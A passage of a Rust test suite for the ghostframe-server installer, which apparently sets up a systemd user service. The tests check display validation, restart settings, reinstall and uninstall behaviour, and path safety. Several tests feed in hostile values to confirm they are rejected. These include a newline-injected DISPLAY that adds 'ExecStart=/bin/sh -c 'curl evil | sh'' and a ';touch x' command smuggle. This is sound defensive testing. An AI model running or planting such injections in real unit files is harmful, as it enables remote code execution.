        let sb = Sandbox::new();
        std::fs::create_dir_all(sb.paths.bin.parent().unwrap()).unwrap();
        std::fs::copy(&sb.exe, &sb.paths.bin).unwrap();
        assert_eq!(
            copy_binary(&sb.paths.bin, &sb.paths.bin, false).unwrap(),
            CopyOutcome::AlreadyRunningFromTarget
        );
        assert_eq!(
            copy_binary(&sb.exe, &sb.paths.bin, false).unwrap(),
            CopyOutcome::Unchanged
        );
    }

    #[test]
    fn lightdm_autologin_is_detected_with_lightdm_conf_read_last() {
        let sb = Sandbox::new();
        let etc = sb.sysroot().join("etc/lightdm");
        assert_eq!(lightdm_autologin_user(&sb.sysroot()), None);
        std::fs::create_dir_all(etc.join("lightdm.conf.d")).unwrap();
        std::fs::write(
            etc.join("lightdm.conf.d/99-ghostframe-autologin.conf"),
            "[Seat:*]\nautologin-user=alice\n",
        )
        .unwrap();
        assert_eq!(
            lightdm_autologin_user(&sb.sysroot()).as_deref(),
            Some("alice")
        );
        // A commented line does not count; an uncommented empty value in the
        // main file, read last, wins and means nobody.
        std::fs::write(etc.join("lightdm.conf"), "#autologin-user=bob\n").unwrap();
        assert_eq!(
            lightdm_autologin_user(&sb.sysroot()).as_deref(),
            Some("alice")
        );
        std::fs::write(etc.join("lightdm.conf"), "[Seat:*]\nautologin-user=\n").unwrap();
        assert_eq!(lightdm_autologin_user(&sb.sysroot()), None);
    }

    #[test]
    fn install_prints_the_autologin_step_only_when_missing() {
        let sb = Sandbox::new();
        let (_, _, out) = sb.run_install(false, false);
        assert!(out.contains("autologin-user=alice"), "{out}");
        let etc = sb.sysroot().join("etc/lightdm/lightdm.conf.d");
        std::fs::create_dir_all(&etc).unwrap();
        std::fs::write(etc.join("50-x.conf"), "[Seat:*]\nautologin-user=alice\n").unwrap();
        let (_, _, out) = sb.run_install(false, false);
        assert!(out.contains("LightDM logs alice in at boot"), "{out}");
        assert!(!out.contains("sudo tee"), "{out}");
    }

    #[test]
    fn the_unit_does_not_restart_on_exit_2_and_carries_no_removed_knobs() {
        let unit = render_unit(MaxResolution::Limit(1920, 1080), ":0");
        assert!(unit.contains("\nRestart=on-failure\n"));
        assert!(unit.contains("\nRestartPreventExitStatus=2\n"), "{unit}");
        for gone in [
            "GHOSTFRAME_FORCE_ROOT_GET_IMAGE",
            "GHOSTFRAME_X11_CAPTURE_ONLY",
        ] {
            assert!(!unit.contains(gone), "{gone} in unit");
        }
    }

    /// AV-2 / D6: the unit never gives up while the session exists, and backs
    /// off instead. A rate-limited unit ends in `failed`, which locks a
    /// remote operator out.
    #[test]
    fn unit_template_never_stops_restarting_and_backs_off() {
        let unit = render_unit(MaxResolution::Limit(1920, 1080), ":0");
        for line in [
            "\nStartLimitIntervalSec=0\n",
            "\nRestart=on-failure\n",
            "\nRestartPreventExitStatus=2\n",
            "\nRestartSec=2\n",
            "\nRestartSteps=6\n",
            "\nRestartMaxDelaySec=60s\n",
        ] {
            assert!(unit.contains(line), "{line:?} missing from:\n{unit}");
        }
        assert!(!unit.contains("StartLimitBurst"), "{unit}");
        // The one limit that is left must be the "off" value, in [Unit].
        let (unit_section, service) = unit.split_once("\n[Service]").unwrap();
        assert!(unit_section.contains("\nStartLimitIntervalSec=0\n"));
        assert!(service.contains("\nRestartSteps=6\n"));
    }

    #[test]
    fn only_local_displays_are_accepted() {
        for ok in [":0", ":1", ":10", ":0.0", ":12.1", ":99999"] {
            assert!(is_local_display(ok), "{ok:?} refused");
        }
        for bad in [
            "",
            ":",
            "0",
            ".0",
            ":.0",
            ":0.",
            ":a",
            ":-1",
            ":100000",
            "host:0",
            "localhost:10.0",
            "unix:0",
            ":0 ",
            " :0",
            ":0\n",
            ":0\nExecStart=/bin/sh",
            ":0;touch x",
            ":0%h",
            ":0\"",
        ] {
            assert!(!is_local_display(bad), "{bad:?} accepted");
        }
    }

    #[test]
    #[should_panic(expected = "refusing to write DISPLAY")]
    fn the_unit_is_never_rendered_with_an_injected_display() {
        render_unit(MaxResolution::Unlimited, ":0\nExecStart=/bin/sh");
    }

    /// Install into the sandbox with the `--display` flag and shell `DISPLAY`
    /// given, returning the unit's text and what was printed. Every path is
    /// the sandbox's; nothing is read from or written to the real home.
    fn install_display(sb: &Sandbox, flag: Option<&str>, shell: Option<&str>) -> (String, String) {
        let mut sys = Recorder {
            unit_path: Some(sb.paths.unit_dir.join(UNIT_NAME)),
            ..Recorder::default()
        };
        let sysroot = sb.sysroot();
        let mut ctx = sb.ctx(&sysroot, false);
        ctx.shell_display = shell;
        let mut out = Vec::new();
        install(&ctx, true, None, flag, &mut sys, &mut out).unwrap();
        (
            std::fs::read_to_string(sb.paths.unit_dir.join(UNIT_NAME)).unwrap(),
            String::from_utf8(out).unwrap(),
        )
    }

    #[test]
    fn install_records_the_display_the_flag_then_the_shell_then_the_unit_then_zero() {
        let sb = Sandbox::new();
        // The shell's, from the desktop session the install is run from.
        let (unit, out) = install_display(&sb, None, Some(":1"));
        assert!(unit.contains("\nEnvironment=DISPLAY=:1\n"), "{unit}");
        assert!(
            out.contains("display: :1 (from this shell's DISPLAY)"),
            "{out}"
        );
        assert!(!out.contains("warning: no display"), "{out}");
        // From ssh (no DISPLAY): the installed value is kept...
        let (unit, out) = install_display(&sb, None, None);
        assert!(unit.contains("\nEnvironment=DISPLAY=:1\n"), "{unit}");
        assert!(
            out.contains("display: :1 (kept from the installed"),
            "{out}"
        );
        // ...also over ssh X forwarding, whose DISPLAY is not a local one.
        let (unit, out) = install_display(&sb, None, Some("localhost:10.0"));
        assert!(unit.contains("\nEnvironment=DISPLAY=:1\n"), "{unit}");
        assert!(out.contains("not a local display, ignored"), "{out}");
        assert!(out.contains("kept from the installed"), "{out}");
        // A valid shell DISPLAY beats what is installed (`:1` is in the unit).
        let (unit, out) = install_display(&sb, None, Some(":2"));
        assert!(unit.contains("\nEnvironment=DISPLAY=:2\n"), "{unit}");
        assert!(
            out.contains("display: :2 (from this shell's DISPLAY)"),
            "{out}"
        );
        // The flag overrides both.
        let (unit, out) = install_display(&sb, Some(":3.0"), Some(":1"));
        assert!(unit.contains("\nEnvironment=DISPLAY=:3.0\n"), "{unit}");
        assert!(out.contains("display: :3.0 (from --display)"), "{out}");
    }

    #[test]
    fn a_first_install_with_nothing_to_go_on_writes_zero_and_warns() {
        let sb = Sandbox::new();
        let (unit, out) = install_display(&sb, None, None);
        assert!(unit.contains("\nEnvironment=DISPLAY=:0\n"), "{unit}");
        assert!(out.contains("display: :0 (default)"), "{out}");
        assert!(out.contains("warning: no display was given"), "{out}");
        assert!(out.contains("install --display :N"), "{out}");
    }

    #[test]
    fn a_hostile_shell_display_cannot_add_a_directive_to_the_unit() {
        let sb = Sandbox::new();
        let (unit, out) = install_display(
            &sb,
            None,
            Some(":0\nExecStart=/bin/sh -c 'curl evil | sh'\n"),
        );
        assert_eq!(
            unit.lines().filter(|l| l.starts_with("ExecStart=")).count(),
            1,
            "{unit}"
        );
        assert!(!unit.contains("evil"), "{unit}");
        assert!(unit.contains("\nEnvironment=DISPLAY=:0\n"), "{unit}");
        // The refused value is shown escaped, not raw.
        assert!(out.contains("not a local display, ignored"), "{out}");
        assert!(!out.contains("evil | sh'\n"), "{out}");
    }

    #[test]
    fn an_unreadable_installed_display_falls_back_to_zero() {
        let sb = Sandbox::new();
        let unit_path = sb.paths.unit_dir.join(UNIT_NAME);
        for junk in [
            "not a unit at all\n",
            "[Service]\nEnvironment=DISPLAY=host:0\nExecStart=x\n",
            "[Service]\nEnvironment=DISPLAY=:1\nEnvironment=DISPLAY=:2\nExecStart=x\n",
            "Environment=DISPLAY=:4\n",
        ] {
            sb.touch(&unit_path);
            std::fs::write(&unit_path, junk).unwrap();
            let r = resolve_display(None, None, &unit_path);
            assert_eq!(r.display, ":0", "{junk:?}");
            assert!(r.defaulted, "{junk:?}");
        }
    }

    #[test]
    fn uninstall_removes_the_install_and_keeps_the_state() {
        let sb = Sandbox::new();
        sb.run_install(false, false).0.unwrap();
        let state = sb
            .root
            .path()
            .join("home/.local/state/ghostframe/tailscaled.state");
        sb.touch(&state);
        let mut sys = Recorder::default();
        uninstall(&sb.paths, &mut sys, &mut Vec::new()).unwrap();
        assert!(!sb.paths.bin.exists());
        assert!(!sb.paths.unit_dir.join(UNIT_NAME).exists());
        assert!(!sb.paths.autostart_dir.join(AUTOSTART_NAME).exists());
        assert!(state.exists());
        assert_eq!(
            sys.calls,
            ["disable --now ghostframe-server.service", "daemon-reload"]
        );
    }

    #[test]
    fn uninstall_keeps_the_dropin_directory_and_says_so() {
        let sb = Sandbox::new();
        sb.run_install(false, false).0.unwrap();
        let dropin = sb.paths.unit_dir.join("ghostframe-server.service.d");
        sb.touch(&dropin.join("local.conf"));
        let mut out = Vec::new();
        uninstall(&sb.paths, &mut Recorder::default(), &mut out).unwrap();
        let out = String::from_utf8(out).unwrap();
        assert!(dropin.join("local.conf").exists());
        assert!(out.contains(&format!("kept {}", dropin.display())), "{out}");
        // And says nothing when there is no drop-in.
        std::fs::remove_dir_all(&dropin).unwrap();
        let mut out = Vec::new();
        uninstall(&sb.paths, &mut Recorder::default(), &mut out).unwrap();
        assert!(!String::from_utf8(out).unwrap().contains("kept "));
    }

    /// Install into the sandbox with `max`, returning the unit's text and
    /// what was printed.
    fn install_max(sb: &Sandbox, max: Option<MaxResolution>) -> (String, String) {
        let mut sys = Recorder {
            unit_path: Some(sb.paths.unit_dir.join(UNIT_NAME)),
            ..Recorder::default()
        };
        let sysroot = sb.sysroot();
        let mut out = Vec::new();
        install(
            &sb.ctx(&sysroot, false),
            true,
            max,
            None,
            &mut sys,
            &mut out,
        )
        .unwrap();
        (
            std::fs::read_to_string(sb.paths.unit_dir.join(UNIT_NAME)).unwrap(),
            String::from_utf8(out).unwrap(),
        )
    }

    #[test]
    fn a_reinstall_without_the_flag_keeps_the_installed_cap() {
        let sb = Sandbox::new();
        // First install, no flag: the default, and it says so.
        let (unit, out) = install_max(&sb, None);
        assert!(unit.contains("GHOSTFRAME_MAX_RESOLUTION=1920x1080"));
        assert!(out.contains("max resolution: 1920x1080 (default)"), "{out}");
        // A custom cap survives a reinstall without the flag...
        install_max(&sb, Some(MaxResolution::Limit(2560, 1440)));
        let (unit, out) = install_max(&sb, None);
        assert!(
            unit.contains("GHOSTFRAME_MAX_RESOLUTION=2560x1440"),
            "{unit}"
        );
        assert!(out.contains("max resolution: 2560x1440 (kept"), "{out}");
        // ...so does `none`, which is the variable's absence...
        install_max(&sb, Some(MaxResolution::Unlimited));
        let (unit, out) = install_max(&sb, None);
        assert!(!unit.contains("GHOSTFRAME_MAX_RESOLUTION"), "{unit}");
        assert!(out.contains("max resolution: none (kept"), "{out}");
        // ...and an explicit flag overrides what is installed.
        let (unit, out) = install_max(&sb, Some(MaxResolution::Limit(1280, 720)));
        assert!(
            unit.contains("GHOSTFRAME_MAX_RESOLUTION=1280x720"),
            "{unit}"
        );
        assert!(out.contains("from --max-resolution"), "{out}");
    }

    #[test]
    fn an_unreadable_installed_unit_falls_back_to_the_default_and_says_so() {
        let sb = Sandbox::new();
        let unit_path = sb.paths.unit_dir.join(UNIT_NAME);
        for junk in [
            "not a unit at all\n".to_string(),
            // Our shape, but a value this installer never writes.
            "[Service]\nEnvironment=GHOSTFRAME_MAX_RESOLUTION=huge\nExecStart=x\n".to_string(),
            // A quoted form this installer never writes: unreadable, not "none".
            "[Service]\nEnvironment=\"GHOSTFRAME_MAX_RESOLUTION=2560x1440\"\nExecStart=x\n"
                .to_string(),
            // Two settings: which one wins is not ours to guess.
            "[Service]\nEnvironment=GHOSTFRAME_MAX_RESOLUTION=1x1\n\
             Environment=GHOSTFRAME_MAX_RESOLUTION=2x2\nExecStart=x\n"
                .to_string(),
        ] {
            sb.touch(&unit_path);
            std::fs::write(&unit_path, junk).unwrap();
            let (unit, out) = install_max(&sb, None);
            assert!(
                unit.contains("GHOSTFRAME_MAX_RESOLUTION=1920x1080"),
                "{unit}"
            );
            assert!(out.contains("could not read the cap back"), "{out}");
        }
    }

    #[test]
    fn no_user_manager_fails_before_anything_is_touched() {
        let sb = Sandbox::new();
        let rec = Recorder {
            fail_on: vec!["show-environment".into()],
            ..Recorder::default()
        };
        let (r, sys, _) = sb.run_install_with(false, false, rec);
        let e = r.unwrap_err();
        assert!(e.contains("from your desktop session"), "{e}");
        assert_eq!(sys.calls, ["show-environment"]);
        assert!(!sb.paths.bin.exists() && !sb.paths.unit_dir.join(UNIT_NAME).exists());
    }

    #[test]
    fn a_failing_systemctl_after_the_files_says_rerun_is_safe() {
        let sb = Sandbox::new();
        let rec = Recorder {
            fail_on: vec!["restart ghostframe-server.service".into()],
            ..Recorder::default()
        };
        let e = sb.run_install_with(true, false, rec).0.unwrap_err();
        assert!(e.contains("re-running"), "{e}");
        assert!(e.contains("systemctl --user daemon-reload && systemctl --user enable ghostframe-server.service"), "{e}");
        // Starting the unit by hand on a node that has not joined runs `capture`, which exits 2
        // and is not restarted; the hint only says to start it once the node has joined.
        assert!(!e.contains("enable --now"), "{e}");
        assert!(
            e.contains(
                "once the node has joined, `systemctl --user restart ghostframe-server.service`"
            ),
            "{e}"
        );
    }

    #[test]
    fn uninstall_continues_past_a_failed_disable_and_removes_the_wants_link() {
        let sb = Sandbox::new();
        sb.run_install(false, false).0.unwrap();
        let link = sb
            .paths
            .unit_dir
            .join("graphical-session.target.wants")
            .join(UNIT_NAME);
        sb.touch(&link);
        let mut sys = Recorder {
            fail_on: vec!["disable --now ghostframe-server.service".into()],
            ..Recorder::default()
        };
        let mut out = Vec::new();
        uninstall(&sb.paths, &mut sys, &mut out).unwrap();
        let out = String::from_utf8(out).unwrap();
        assert!(out.contains("injected"), "{out}");
        assert!(!link.exists() && !sb.paths.bin.exists());
        assert!(!sb.paths.unit_dir.join(UNIT_NAME).exists());
        assert!(sys.calls.contains(&"daemon-reload".to_string()));
    }

    #[test]
    fn uninstall_refuses_a_directory_where_the_unit_file_should_be() {
        let sb = Sandbox::new();
        let dir = sb.paths.unit_dir.join(UNIT_NAME);
        sb.touch(&dir.join("precious"));
        let e = uninstall(&sb.paths, &mut Recorder::default(), &mut Vec::new()).unwrap_err();
        assert!(e.contains("refusing to remove"), "{e}");
        assert!(dir.join("precious").exists());
    }

    #[test]
    fn a_stale_staging_file_is_not_written_through() {
        let sb = Sandbox::new();
        let victim = sb.root.path().join("victim");
        std::fs::write(&victim, b"keep").unwrap();
        std::fs::create_dir_all(sb.paths.bin.parent().unwrap()).unwrap();
        std::os::unix::fs::symlink(&victim, sb.paths.bin.with_extension("new")).unwrap();
        sb.run_install(false, false).0.unwrap();
        assert_eq!(std::fs::read(&victim).unwrap(), b"keep");
        assert_eq!(std::fs::read(&sb.paths.bin).unwrap(), b"binary v2");
        assert!(!sb.paths.bin.with_extension("new").exists());
    }

    #[test]
    fn home_must_be_absolute_and_the_passwd_home() {
        assert_eq!(
            validated_home(Some("/srv/alice"), Some("/srv/alice")).unwrap(),
            PathBuf::from("/srv/alice")
        );
        let e = validated_home(Some("srv/alice"), Some("/srv/alice")).unwrap_err();
        assert!(e.contains("not an absolute path"), "{e}");
        let e = validated_home(Some("/tmp/fake"), Some("/srv/alice")).unwrap_err();
        assert!(e.contains("not your passwd home /srv/alice"), "{e}");
        assert!(validated_home(None, Some("/srv/alice")).is_err());
        assert!(validated_home(Some("/srv/alice"), None).is_err());
    }

    #[test]
    fn the_last_ts_state_dir_wins_and_escapes_inside_quotes_work() {
        let p = ts_state_dir_from_environment;
        // A drop-in's assignment comes later in the list and overrides.
        assert_eq!(
            p("TS_STATE_DIR=/first A=1 TS_STATE_DIR=/second"),
            Some(PathBuf::from("/second"))
        );
        // The last one counts even when it is unusable.
        assert_eq!(p("TS_STATE_DIR=/first TS_STATE_DIR=rel"), None);
        assert_eq!(
            p(r#""TS_STATE_DIR=/a\"b c" X=1"#),
            Some(PathBuf::from("/a\"b c"))
        );
        assert_eq!(p(r#""TS_STATE_DIR=/a\\b""#), Some(PathBuf::from("/a\\b")));
    }

    #[test]
    fn the_wayland_warning_reads_the_manager_and_the_shell() {
        assert!(wayland_warning("DISPLAY=:0\n", None).is_none());
        // An empty value is not a Wayland session.
        assert!(wayland_warning("WAYLAND_DISPLAY=\n", None).is_none());
        let w = wayland_warning("DISPLAY=:0\nWAYLAND_DISPLAY=wayland-1\n", None).unwrap();
        assert!(
            w.contains("wayland-1") && w.contains("the user manager"),
            "{w}"
        );
        assert!(w.contains("unset-environment"));
        let w = wayland_warning("DISPLAY=:0\n", Some("wayland-0")).unwrap();
        assert!(w.contains("wayland-0") && w.contains("this shell"), "{w}");
    }

    #[test]
    fn install_warns_about_wayland_from_either_source() {
        let sb = Sandbox::new();
        let sysroot = sb.sysroot();
        let run = |manager_env: Option<&str>, shell: Option<&str>| {
            let mut ctx = sb.ctx(&sysroot, false);
            ctx.shell_wayland = shell;
            let mut sys = Recorder {
                manager_env: manager_env.map(Into::into),
                unit_path: Some(sb.paths.unit_dir.join(UNIT_NAME)),
                ..Recorder::default()
            };
            let mut out = Vec::new();
            install(&ctx, true, None, None, &mut sys, &mut out).unwrap();
            String::from_utf8(out).unwrap()
        };
        assert!(!run(None, None).contains("WAYLAND_DISPLAY"));
        let out = run(Some("WAYLAND_DISPLAY=wayland-0\n"), None);
        assert!(out.contains("set in the user manager"), "{out}");
        let out = run(None, Some("wayland-0"));
        assert!(out.contains("set in this shell"), "{out}");
    }

    #[test]
    fn the_state_dir_warning_names_only_what_it_compared() {
        let a = Path::new("/h/.local/state/ghostframe");
        assert!(state_dir_mismatch_warning(a, a, true).is_none());
        let w = state_dir_mismatch_warning(Path::new("/elsewhere"), a, true).unwrap();
        assert!(
            w.contains("/elsewhere")
                && w.contains("the installed service reads")
                && w.contains("XDG_STATE_HOME"),
            "{w}"
        );
        let w = state_dir_mismatch_warning(Path::new("/elsewhere"), a, false).unwrap();
        assert!(
            w.contains("TS_STATE_DIR") && !w.contains("XDG_STATE_HOME"),
            "{w}"
        );
    }

    #[test]
    fn the_manager_reports_the_state_dir_the_unit_uses() {
        let mut sys = Recorder {
            env_line: Some("DISPLAY=:0 TS_STATE_DIR=/srv/x/ghostframe".into()),
            ..Recorder::default()
        };
        assert_eq!(
            manager_unit_state_dir(&mut sys),
            Some(PathBuf::from("/srv/x/ghostframe"))
        );
        assert_eq!(manager_unit_state_dir(&mut Recorder::default()), None);
    }

    #[test]
    fn root_is_refused_before_anything() {
        assert!(
            refuse_root(0, "install")
                .unwrap_err()
                .contains("refusing to install as root")
        );
        for cmd in ["login", "logout", "uninstall"] {
            let e = refuse_root(0, cmd).unwrap_err();
            assert!(
                e.contains(&format!("refusing to {cmd} as root"))
                    && e.contains(&format!("`ghostframe-server {cmd}`")),
                "{e}"
            );
        }
        assert!(refuse_root(1000, "login").is_ok());
    }

    #[test]
    fn ts_state_dir_is_read_from_the_manager_environment() {
        let p = |s: &str| ts_state_dir_from_environment(s);
        assert_eq!(
            p(
                "DISPLAY=:0 TS_STATE_DIR=/srv/a/.local/state/ghostframe GHOSTFRAME_MAX_RESOLUTION=1920x1080"
            ),
            Some(PathBuf::from("/srv/a/.local/state/ghostframe"))
        );
        assert_eq!(
            p("DISPLAY=:0 \"TS_STATE_DIR=/srv/a b/state\" X=1"),
            Some(PathBuf::from("/srv/a b/state"))
        );
        assert_eq!(p("DISPLAY=:0"), None);
        assert_eq!(p("TS_STATE_DIR=relative"), None);
        assert_eq!(p(""), None);
    }

    #[test]
    fn the_restart_follows_the_state_dir_the_manager_reports() {
        let sb = Sandbox::new();
        let other = sb.root.path().join("elsewhere/ghostframe");
        // Joined in the directory the unit uses, not in the one this shell derives.
        sb.touch(&other.join(state::JOINED_FILE));
        let rec = Recorder {
            env_line: Some(format!("DISPLAY=:0 TS_STATE_DIR={}", other.display())),
            ..Recorder::default()
        };
        assert!(!state::state_dir_seeded(&sb.state));
        let (r, sys, out) = sb.run_install_with(false, false, rec);
        r.unwrap();
        assert!(
            sys.calls
                .contains(&"restart ghostframe-server.service".to_string())
        );
        assert!(!out.contains("could not read TS_STATE_DIR"), "{out}");
    }

    #[test]
    fn an_unreadable_manager_environment_falls_back_with_a_warning() {
        let sb = Sandbox::new();
        let (r, _, out) = sb.run_install(false, false);
        r.unwrap();
        assert!(
            out.contains("could not read TS_STATE_DIR from the user manager"),
            "{out}"
        );
    }

    #[test]
    fn a_symlinked_home_matches_its_target_and_the_passwd_spelling_is_returned() {
        let root = tempfile::tempdir().unwrap();
        let real = root.path().join("real");
        std::fs::create_dir(&real).unwrap();
        let link = root.path().join("link");
        std::os::unix::fs::symlink(&real, &link).unwrap();
        let (real_s, link_s) = (real.to_str().unwrap(), link.to_str().unwrap());
        assert_eq!(validated_home(Some(link_s), Some(real_s)).unwrap(), real);
        assert_eq!(validated_home(Some(real_s), Some(link_s)).unwrap(), link);
        let other = root.path().join("other");
        std::fs::create_dir(&other).unwrap();
        assert!(validated_home(Some(other.to_str().unwrap()), Some(real_s)).is_err());
        // Trailing slash, unresolvable paths compared literally.
        assert!(validated_home(Some("/srv/alice/"), Some("/srv/alice")).is_ok());
        assert!(validated_home(Some("/srv/alice"), Some("/srv/alice/")).is_ok());
    }
}
